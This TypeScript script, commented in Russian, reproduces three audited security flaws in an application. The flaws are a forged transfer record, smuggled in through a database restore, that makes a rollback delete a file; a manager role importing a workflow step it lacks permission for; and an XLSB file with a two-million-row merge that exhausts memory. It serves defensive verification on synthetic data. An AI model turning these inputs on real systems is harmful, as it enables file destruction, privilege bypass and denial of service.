// Воспроизведение трёх дефектов безопасности, найденных Codex (AUD-S01/S02/S03), собственным кодом.
// Запуск: npx tsx security-repro.mts <корень_дерева_с_src>   (например, чистый экспорт HEAD или текущее дерево).
// Всё происходит во временных папках; «жертва» — синтетический файл.
import fs from "node:fs";
import os from "node:os";
import path from "node:path";
import { createHash, randomUUID } from "node:crypto";
import { pathToFileURL } from "node:url";
const tree = path.resolve(process.argv[2] ?? ".");
const src = pathToFileURL(path.join(tree, "src") + path.sep).href;
const { Service } = await import(src + "core/service.ts");
const { roleCapabilities } = await import(src + "shared/permissions.ts");
const XLSX = (await import("xlsx")).default ?? (await import("xlsx"));
const { readTableFile } = await import(src + "core/table/formats.ts");

const out: Record<string, unknown> = { tree };
const tmp = () => fs.mkdtempSync(path.join(os.tmpdir(), "sf-secrepro-"));
const cleanup: string[] = [];

// ---------- S01: восстановленная БД повторно использует локально «доверенный» ID переноса ----------
{
  const root = tmp(); cleanup.push(root);
  const target = new Service(path.join(root, "target"));
  const incoming = new Service(path.join(root, "incoming"));
  const id = randomUUID();
  target.localTransfers.add(id); // как будто ID был у реального локального переноса (например, из старой копии)
  const victim = path.join(root, "synthetic-victim.txt");
  const contents = "СИНТЕТИЧЕСКИЕ ДАННЫЕ - СОХРАНИТЬ";
  fs.writeFileSync(victim, contents);
  const outputs = [{ role: "output", file: victim, rows: 1, bytes: Buffer.byteLength(contents), hash: createHash("sha256").update(contents).digest("hex") }];
  incoming.db.run(
    "INSERT INTO transfer_runs(id,created,finished,mode,template,status,summary,sources,outputs,backup,log,error) VALUES(?,?,?,'copy',NULL,'done','{}','[]',?,NULL,'{}',NULL)",
    id, new Date().toISOString(), new Date().toISOString(), JSON.stringify(outputs),
  );
  const backup = path.join(root, "incoming.sqlite");
  await incoming.db.backupTo(backup);
  await target.restore(backup);
  let verdict = "";
  try { await target.execute("transferRollback", { id }); verdict = "откат ВЫПОЛНЕН"; } catch (e) { verdict = "отказ: " + (e as Error).message; }
  out["S01 откат по подменённой записи"] = verdict;
  out["S01 файл-жертва существует после попытки"] = fs.existsSync(victim);
  for (const s of [target, incoming]) { s.workflow.dispose(); s.db.close(); }
}

// ---------- S02: менеджер импортирует сценарий с шагом cloudSync (право integrations) ----------
{
  const root = tmp(); cleanup.push(root);
  const svc = new Service(path.join(root, "data"));
  const file = path.join(root, "wf.json");
  fs.writeFileSync(file, JSON.stringify({
    format: "storeflow-workflow", version: 1,
    workflow: { name: "Синтетический cloudSync", enabled: false, trigger: { kind: "manual" }, steps: [{ id: randomUUID(), kind: "cloudSync", profile: randomUUID(), retries: 0, retryDelaySec: 60 }] },
  }));
  const manager = roleCapabilities.manager;
  out["S02 у менеджера есть integrations"] = manager.includes("integrations");
  let verdict = "";
  try {
    // 6-й аргумент (права вызывающего) существует только в исправленном дереве; в старом он игнорируется
    await (svc.execute as (...a: unknown[]) => Promise<unknown>)("workflowImport", {}, file, undefined, undefined, manager);
    verdict = "импорт ВЫПОЛНЕН (шаг cloudSync принят от роли без права integrations)";
  } catch (e) { verdict = "отказ: " + (e as Error).message; }
  out["S02 импорт менеджером"] = verdict;
  out["S02 сценариев в базе"] = (await svc.execute("workflowList", {}) as unknown[]).length;
  svc.workflow.dispose(); svc.db.close();
}

// ---------- S03: XLSB с гигантским объединением ячеек ----------
{
  const root = tmp(); cleanup.push(root);
  const file = path.join(root, "oversized-merge.xlsb");
  const book = XLSX.utils.book_new();
  const sheet = XLSX.utils.aoa_to_sheet([["SKU", "Name"], ["007", "Synthetic"]]);
  sheet["!merges"] = [{ s: { r: 1, c: 0 }, e: { r: 2_000_000, c: 1 } }];
  XLSX.utils.book_append_sheet(book, sheet, "Data");
  fs.writeFileSync(file, XLSX.write(book, { type: "buffer", bookType: "xlsb" }));
  const rssBefore = process.memoryUsage().rss;
  const started = Date.now();
  let verdict = "";
  try { const t = await readTableFile(file); verdict = "прочитан, строк: " + t.sheets[0].rows.length; } catch (e) { verdict = "отказ: " + (e as Error).message.slice(0, 120); }
  out["S03 XLSB с объединением на 2 млн строк"] = verdict;
  out["S03 время, мс"] = Date.now() - started;
  out["S03 прирост RSS, МБ"] = Math.round((process.memoryUsage().rss - rssBefore) / 1048576);
}
for (const d of cleanup) fs.rmSync(d, { recursive: true, force: true });
console.log(JSON.stringify(out, null, 1));
